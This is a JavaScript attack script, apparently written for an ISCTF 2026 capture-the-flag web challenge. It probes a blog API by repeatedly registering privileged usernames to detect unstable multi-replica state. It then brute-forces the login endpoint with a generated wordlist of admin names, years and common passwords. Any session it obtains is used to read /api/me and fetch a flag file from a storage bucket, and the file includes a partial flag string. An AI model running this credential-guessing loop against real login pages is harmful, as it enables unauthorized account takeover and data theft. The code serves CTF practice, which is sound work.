import { req } from './cli.mjs';

const B = 'blog-assets-1250000000';
const sidOf = r => (r.headers?.['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
const raw = s => ({ method: 'POST', headers: { 'Content-Type': 'application/json' }, body: s });

// ---------- 1. replica / state-instability detector ----------
console.log('=== 1) repeated 409 check (detect multi-replica in-memory user maps) ===');
const names = ['prototype', 'admin', 'administrator', 'root', 'coinsheep', 'owner', 'webmaster', 'master', 'isctf'];
for (const n of names) {
  const out = [];
  for (let i = 0; i < 10; i++) {
    const r = await req('/api/register', raw(`{"username":"${n}","password":"zz_${i}_${Date.now()}"}`));
    out.push(r.status);
  }
  const uniq = [...new Set(out)];
  console.log(`  ${n.padEnd(15)} ${out.join(',')}   ${uniq.length > 1 ? '<<< UNSTABLE ' + uniq.join('/') : ''}`);
}

// ---------- 2. password fuzz against the pre-existing accounts ----------
const bases = ['coinsheep', 'owner', 'webmaster', 'master', 'isctf', 'admin', 'administrator', 'root'];
const tails = ['', '2026', '2025', '2024', '123', '1234', '12345', '123456', '1', '01', '!', '@', '#',
  '@2026', '@2025', '2026!', '2025!', '_2026', '-2026', '.2026', '2026@', '2026#',
  'isctf', 'isctf2026', 'ISCTF2026', 'ISCTF', 'blog', 'blog2026', 'Blog2026', 'blog_2026',
  'pass', 'passw0rd', 'Passw0rd', 'Passw0rd!', 'p@ssw0rd', 'P@ssw0rd!', 'password', 'Password',
  'Password1', 'Password123', 'admin', 'Admin', 'admin123', 'Admin123', 'root', 'toor',
  'qwerty', 'qwer1234', 'abc123', '111111', '000000', '88888888', '666666',
  'coinsheep2026', 'coin', 'sheep', 'coin_sheep', 'CoinSheep', 'Coinsheep',
  'suisuinian', '碎碎念', 'zhanzhu', 'zhanshu', 'siteowner', 'site_owner', 'siteadmin', 'site_admin'];
const common = ['admin', 'password', '123456', '123456789', 'admin123', 'root', 'toor', 'test', 'guest',
  'isctf', 'ISCTF', 'isctf2026', 'ISCTF2026', 'blog2026', 'Blog2026', 'flag', 'ISCTF{83e2c9514209f',
  '83e2c9514209f', '2026', '2025', 'Passw0rd!', 'p@ssw0rd', 'P@ssw0rd', 'qwer1234', 'admin@123'];

console.log('\n=== 2) password fuzz on pre-existing accounts ===');
let hits = [];
const cands = new Set();
for (const b of bases) for (const t of tails) cands.add(b + t);
for (const c of common) cands.add(c);
const list = [...cands];
console.log(`  candidates: ${list.length}`);

for (const user of bases) {
  let n = 0;
  for (const pw of list) {
    const r = await req('/api/login', raw(JSON.stringify({ username: user, password: pw })));
    n++;
    if (r.status !== 401) {
      console.log(`  *** HIT ${user} : ${JSON.stringify(pw)} -> ${r.status} ${r.text}`);
      hits.push({ user, pw, status: r.status, sid: sidOf(r) });
      if (r.status === 200) {
        const sid = sidOf(r);
        const me = await req('/api/me', { sid });
        const cos = await req(`/cos/${B}/flag-part2.txt`, { sid });
        console.log(`      me=${me.status} ${me.text}  cos=${cos.status} ${cos.text.replace(/\s+/g, ' ').slice(0, 200)}`);
      }
      break;
    }
  }
  console.log(`  ${user.padEnd(15)} tried ${n} -> ${hits.some(h => h.user === user) ? 'HIT' : 'all 401'}`);
}

console.log('\nHITS:', JSON.stringify(hits, null, 2));
